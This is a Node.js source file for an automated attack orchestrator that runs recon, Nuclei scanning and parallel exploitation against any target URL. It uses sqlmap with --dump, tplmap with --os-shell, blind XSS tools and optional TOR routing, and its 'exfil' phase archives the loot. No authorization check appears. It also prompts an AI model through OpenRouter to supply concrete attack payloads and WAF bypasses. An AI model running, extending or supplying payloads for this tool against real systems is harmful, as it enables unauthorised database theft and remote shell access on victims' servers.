#!/usr/bin/env node
/**
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  PHANTOM ORCHESTRATOR v1.0                                     ║
 * ║  Port of Phantom Intelligence v7.1 — AI Red Team Orchestrator  ║
 * ║  Integrated into OMNI module system                            ║
 * ╚══════════════════════════════════════════════════════════════════╝
 *
 * Capabilities:
 *  - Multi-phase autonomous chain (Recon → AI → Scan → Exploit → Exfil)
 *  - Wayback machine endpoint discovery
 *  - AI-powered attack strategy generation (OpenRouter)
 *  - Nuclei aggressive vulnerability scanning
 *  - Parallel multi-vector exploitation (SQLmap, TPLmap, XSStrike)
 *  - Automated exfiltration and archiving
 *  - TOR/proxychains support
 */

const fs = require('fs');
const path = require('path');
const { execSync, exec } = require('child_process');
const axios = require('axios');

class PhantomOrchestrator {
  constructor(config = {}) {
    this.cfg = {
      outputDir: config.outputDir || path.join(__dirname, '..', 'output', 'phantom'),
      openRouterKey: config.openRouterKey || process.env.OPENROUTER_API_KEY || '',
      aiModel: config.aiModel || process.env.OPENROUTER_MODEL || 'anthropic/claude-3.5-sonnet',
      torEnabled: config.torEnabled || false,
      maxThreads: config.maxThreads || 50,
      timeoutPhase: config.timeoutPhase || 600000,
      callbackHost: config.callbackHost || '127.0.0.1',
      callbackPort: config.callbackPort || '4444',
      ...config
    };

    if (!fs.existsSync(this.cfg.outputDir)) {
      fs.mkdirSync(this.cfg.outputDir, { recursive: true });
    }

    this.ops = new Map();
    this._resolveTools();
  }

  _resolveTools() {
    this.tools = {};
    const toolsList = {
      sqlmap: path.join(process.env.HOME, 'pentest/venv/bin/sqlmap'),
      tplmap: path.join(process.env.HOME, 'pentest/tplmap/tplmap.py'),
      xsstrike: path.join(process.env.HOME, 'pentest/tools/XSStrike/xsstrike.py'),
      nuclei: 'nuclei',
      waybackurls: 'waybackurls',
      gau: path.join(process.env.HOME, 'go/bin/gau'),
      katana: 'katana',
      httpx: 'httpx',
      subfinder: 'subfinder',
      naabu: 'naabu',
      dalfox: 'dalfox'
    };

    for (const [name, defaultPath] of Object.entries(toolsList)) {
      try {
        const resolved = execSync(`which ${defaultPath} 2>/dev/null || echo "${defaultPath}"`, { encoding: 'utf8' }).trim();
        this.tools[name] = { available: fs.existsSync(resolved) || !!execSync(`which ${name} 2>/dev/null || true`, { encoding: 'utf8' }).trim(), path: resolved };
      } catch {
        this.tools[name] = { available: false, path: defaultPath };
      }
    }
  }

  getAvailableTools() {
    return Object.entries(this.tools).map(([k, v]) => ({ name: k, ...v }));
  }

  async askAI(prompt, systemRole) {
    if (!this.cfg.openRouterKey) return null;
    try {
      const res = await axios.post('https://openrouter.ai/api/v1/chat/completions', {
        model: this.cfg.aiModel,
        messages: [
          { role: 'system', content: systemRole || 'Expert Red Team operator. Provide concrete attack payloads, vulnerability assessments, and exploitation strategies. Be direct and technical.' },
          { role: 'user', content: prompt }
        ],
        temperature: 0.5,
        max_tokens: 4000
      }, {
        headers: { 'Authorization': `Bearer ${this.cfg.openRouterKey}`, 'Content-Type': 'application/json' },
        timeout: 45000
      });
      return res.data.choices[0].message.content;
    } catch (e) { return null; }
  }

  _exec(cmd, workDir, timeout) {
    return new Promise((resolve) => {
      const finalCmd = this.cfg.torEnabled ? `proxychains -q ${cmd}` : cmd;
      exec(finalCmd, {
        cwd: workDir || this.cfg.outputDir,
        env: { ...process.env, PATH: `${process.env.PATH}:${process.env.HOME}/.local/bin:${process.env.HOME}/go/bin` },
        timeout: timeout || this.cfg.timeoutPhase,
        maxBuffer: 50 * 1024 * 1024
      }, (err, stdout, stderr) => {
        resolve({ stdout: stdout || '', stderr: stderr || '', error: err ? err.message : null });
      });
    });
  }

  // ═══════════════════════════════════════════════════════════════════
  //  ENDPOINT DISCOVERY
  // ═══════════════════════════════════════════════════════════════════

  async discoverEndpoints(target, options = {}) {
    const workDir = options.workDir || this.cfg.outputDir;
    const outFile = path.join(workDir, `${this._sanitize(target)}_endpoints.txt`);
    const allEndpoints = new Set();

    // waybackurls
    try {
      const result = execSync(`echo "${target}" | waybackurls 2>/dev/null | sort -u`, { encoding: 'utf8', timeout: 60000 });
      result.split('\n').filter(Boolean).forEach(e => allEndpoints.add(e));
    } catch {}

    // gau (getallurls)
    if (this.tools.gau?.available) {
      try {
        const result = execSync(`echo "${target}" | gau --subs 2>/dev/null`, { encoding: 'utf8', timeout: 60000 });
        result.split('\n').filter(Boolean).forEach(e => allEndpoints.add(e));
      } catch {}
    }

    // katana crawl
    if (this.tools.katana?.available) {
      try {
        const result = execSync(`echo "${target}" | katana -d 3 -silent 2>/dev/null`, { encoding: 'utf8', timeout: 120000 });
        result.split('\n').filter(Boolean).forEach(e => allEndpoints.add(e));
      } catch {}
    }

    const endpoints = [...allEndpoints].sort();
    fs.writeFileSync(outFile, endpoints.join('\n'));

    // Categorize endpoints
    const categorized = {
      jsFiles: endpoints.filter(e => e.endsWith('.js')),
      apiEndpoints: endpoints.filter(e => e.includes('/api/') || e.includes('/v1/') || e.includes('/v2/') || e.includes('graphql')),
      withParams: endpoints.filter(e => e.includes('?')),
      adminPaths: endpoints.filter(e => /admin|dashboard|panel|manage|config/i.test(e)),
      loginPages: endpoints.filter(e => /login|signin|auth|oauth/i.test(e)),
      total: endpoints.length
    };

    return { success: true, target, ...categorized, file: outFile, endpoints: endpoints.slice(0, 200) };
  }

  // ═══════════════════════════════════════════════════════════════════
  //  AI ATTACK STRATEGY
  // ═══════════════════════════════════════════════════════════════════

  async generateStrategy(target, reconData = {}, options = {}) {
    const { endpoints = [], techStack = [], vulnerabilities = [] } = reconData;

    const prompt = `TARGET: ${target}

RECONNAISSANCE DATA:
- Endpoints found: ${endpoints.length || 'N/A'}
- Sample endpoints: ${(endpoints || []).slice(0, 20).join('\n')}
- Technologies: ${(techStack || []).join(', ') || 'Unknown'}
- Known vulnerabilities: ${(vulnerabilities || []).join(', ') || 'None'}

As an expert Red Team operator, analyze this target and provide:
1. Attack surface assessment (criticality: HIGH/MEDIUM/LOW)
2. Top 3 most promising attack vectors with specific payloads
3. Recommended tools and their exact commands
4. Potential attack chains (e.g., SQLi → data exfil → credential reuse)
5. WAF bypass recommendations if applicable
6. Estimated time to compromise for each vector

Be specific and technical. Provide actual payloads, not generic descriptions.`;

    const strategy = await this.askAI(prompt);
    return { success: !!strategy, strategy, target };
  }

  // ═══════════════════════════════════════════════════════════════════
  //  NUCLEI AGGRESSIVE SCAN
  // ═══════════════════════════════════════════════════════════════════

  async nucleiScan(target, options = {}) {
    const workDir = options.workDir || this.cfg.outputDir;
    const outFile = path.join(workDir, `${this._sanitize(target)}_nuclei.txt`);
    const templatesDir = path.join(process.env.HOME, 'pentest/nuclei-templates');
    const severity = options.severity || 'critical,high,medium';
    const startTime = Date.now();

    if (!this.tools.nuclei?.available) {
      return { success: false, error: 'Nuclei not available' };
    }

    try {
      await this._exec(
        `nuclei -u "${target}" -t "${templatesDir}" -severity ${severity} -silent -o "${outFile}" -timeout 8 -retries 1 -stats -stats-interval 10 2>&1`,
        workDir, 300000
      );

      let findings = [];
      try { findings = fs.readFileSync(outFile, 'utf8').split('\n').filter(Boolean); } catch {}

      // Parse findings for severity
      const critical = findings.filter(f => f.includes('[critical]')).length;
      const high = findings.filter(f => f.includes('[high]')).length;
      const medium = findings.filter(f => f.includes('[medium]')).length;

      return {
        success: true, target, totalFindings: findings.length,
        critical, high, medium,
        findings: findings.slice(0, 100),
        duration: Math.floor((Date.now() - startTime) / 1000),
        file: outFile
      };
    } catch (e) {
      return { success: false, target, error: e.message };
    }
  }

  // ═══════════════════════════════════════════════════════════════════
  //  PARALLEL MULTI-VECTOR EXPLOITATION
  // ═══════════════════════════════════════════════════════════════════

  async multiExploit(target, options = {}) {
    const workDir = options.workDir || this.cfg.outputDir;
    const startTime = Date.now();
    const results = {};

    const exploitTasks = [];

    // SQLMap
    if (this.tools.sqlmap?.available) {
      exploitTasks.push(
        this._exec(
          `python3 ${this.tools.sqlmap.path} -u "${target}" --batch --random-agent --level=3 --risk=2 --dbs --dump --threads=10 --output-dir="${workDir}/sqlmap" 2>&1`,
          workDir, 600000
        ).then(r => { results.sqlmap = { success: !r.error, output: r.stdout?.slice(0, 3000) || '' }; })
      );
    }

    // TPLmap (SSTI)
    if (this.tools.tplmap?.available && target.includes('?')) {
      exploitTasks.push(
        this._exec(
          `python3 ${this.tools.tplmap.path} -u "${target}" --os-shell --batch 2>&1 > "${workDir}/tplmap.log"`,
          workDir, 300000
        ).then(r => { results.tplmap = { success: !r.error, output: r.stdout?.slice(0, 2000) || '' }; })
      );
    }

    // XSStrike
    if (this.tools.xsstrike?.available && target.includes('?')) {
      exploitTasks.push(
        this._exec(
          `python3 ${this.tools.xsstrike.path} -u "${target}" --crawl --blind --console-log-level WARNING 2>&1 > "${workDir}/xsstrike.log"`,
          workDir, 300000
        ).then(r => { results.xsstrike = { success: !r.error, output: r.stdout?.slice(0, 2000) || '' }; })
      );
    }

    // Dalfox (XSS)
    if (this.tools.dalfox?.available) {
      exploitTasks.push(
        this._exec(
          `dalfox url "${target}" --silence --skip-bav -o "${workDir}/dalfox.txt" 2>&1`,
          workDir, 300000
        ).then(r => { results.dalfox = { success: !r.error, output: r.stdout?.slice(0, 2000) || '' }; })
      );
    }

    await Promise.allSettled(exploitTasks);

    return {
      success: true, target,
      toolsUsed: Object.keys(results).length,
      results,
      duration: Math.floor((Date.now() - startTime) / 1000)
    };
  }

  // ═══════════════════════════════════════════════════════════════════
  //  FULL ORCHESTRATION CHAIN
  // ═══════════════════════════════════════════════════════════════════

  async launchFullChain(target, options = {}) {
    const opId = `PHANTOM_${Date.now().toString(36).toUpperCase()}`;
    const workDir = path.join(this.cfg.outputDir, opId);
    fs.mkdirSync(workDir, { recursive: true });

    const op = { id: opId, target, dir: workDir, status: 'INIT', startTime: Date.now(), phases: {}, findings: [], logs: [] };
    this.ops.set(opId, op);

    const log = (msg) => { op.logs.push({ time: Date.now(), message: msg }); if (options.onLog) options.onLog(opId, msg); };
    log(`PHANTOM initiated on ${target}`);

    try {
      // Phase 1: Endpoint Discovery
      op.status = 'PHASE1_DISCOVER';
      op.phases.discover = { start: Date.now() };
      log('Phase 1/5: Endpoint Discovery');
      op.results = op.results || {};
      op.results.endpoints = await this.discoverEndpoints(target, { workDir });
      log(`  → ${op.results.endpoints.total || 0} endpoints (${op.results.endpoints.apiEndpoints?.length || 0} API, ${op.results.endpoints.withParams?.length || 0} with params)`);
      op.phases.discover.end = Date.now();

      // Phase 2: Nuclei Scan
      op.status = 'PHASE2_SCAN';
      op.phases.scan = { start: Date.now() };
      log('Phase 2/5: Nuclei Vulnerability Scan');
      op.results.nuclei = await this.nucleiScan(target, { workDir });
      log(`  → ${op.results.nuclei.totalFindings || 0} findings (${op.results.nuclei.critical || 0} critical, ${op.results.nuclei.high || 0} high)`);
      op.phases.scan.end = Date.now();

      // Phase 3: AI Strategy
      op.status = 'PHASE3_AI';
      op.phases.ai = { start: Date.now() };
      log('Phase 3/5: AI Strategy Generation');
      op.results.strategy = await this.generateStrategy(target, {
        endpoints: op.results.endpoints?.endpoints || [],
        vulnerabilities: op.results.nuclei?.findings || []
      }, { workDir });
      log(`  → Strategy generated (${op.results.strategy?.strategy?.length || 0} chars)`);
      fs.writeFileSync(path.join(workDir, 'strategy.txt'), op.results.strategy?.strategy || 'N/A');
      op.phases.ai.end = Date.now();

      // Phase 4: Multi-Vector Exploit
      op.status = 'PHASE4_EXPLOIT';
      op.phases.exploit = { start: Date.now() };
      log('Phase 4/5: Parallel Multi-Vector Exploitation');
      op.results.exploits = await this.multiExploit(target, { workDir });
      log(`  → ${op.results.exploits.toolsUsed || 0} exploit tools executed`);
      op.phases.exploit.end = Date.now();

      // Phase 5: Exfiltration
      op.status = 'PHASE5_EXFIL';
      op.phases.exfil = { start: Date.now() };
      log('Phase 5/5: Exfiltration & Archive');
      const archiveName = `${opId}_PHANTOM.tar.gz`;
      const archivePath = path.join(this.cfg.outputDir, archiveName);
      try { execSync(`tar -czf "${archivePath}" -C "${this.cfg.outputDir}" "${opId}"`, { stdio: 'pipe' }); } catch {}
      op.phases.exfil.end = Date.now();

      op.status = 'COMPLETE';
      op.endTime = Date.now();

      const summary = {
        opId, target, startTime: op.startTime, endTime: op.endTime,
        totalDuration: Math.floor((op.endTime - op.startTime) / 1000),
        phases: {
          discover: Math.floor((op.phases.discover.end - op.phases.discover.start) / 1000),
          scan: Math.floor((op.phases.scan.end - op.phases.scan.start) / 1000),
          ai: Math.floor((op.phases.ai.end - op.phases.ai.start) / 1000),
          exploit: Math.floor((op.phases.exploit.end - op.phases.exploit.start) / 1000),
          exfil: Math.floor((op.phases.exfil.end - op.phases.exfil.start) / 1000)
        },
        endpoints: op.results.endpoints?.total || 0,
        nucleiFindings: op.results.nuclei?.totalFindings || 0,
        nucleiCritical: op.results.nuclei?.critical || 0,
        toolsUsed: op.results.exploits?.toolsUsed || 0,
        archive: archiveName
      };

      fs.writeFileSync(path.join(workDir, 'summary.json'), JSON.stringify(summary, null, 2));
      log(`PHANTOM operation complete (${summary.totalDuration}s)`);

      return { success: true, opId, summary, workDir, archivePath };

    } catch (e) {
      op.status = 'FAILED';
      log(`Operation failed: ${e.message}`);
      return { success: false, opId, error: e.message };
    }
  }

  _sanitize(name) {
    return name.replace(/^https?:\/\//, '').replace(/[^a-zA-Z0-9.-]/g, '_').slice(0, 80);
  }

  getOps() { const r = []; this.ops.forEach((v, k) => r.push({ id: k, target: v.target, status: v.status, startTime: v.startTime })); return r; }
  getOp(opId) { return this.ops.get(opId) || null; }
  killOp(opId) { this.ops.delete(opId); return true; }
  getOpLogs(opId) { const op = this.ops.get(opId); return op ? (op.logs || []) : []; }
}

module.exports = PhantomOrchestrator;
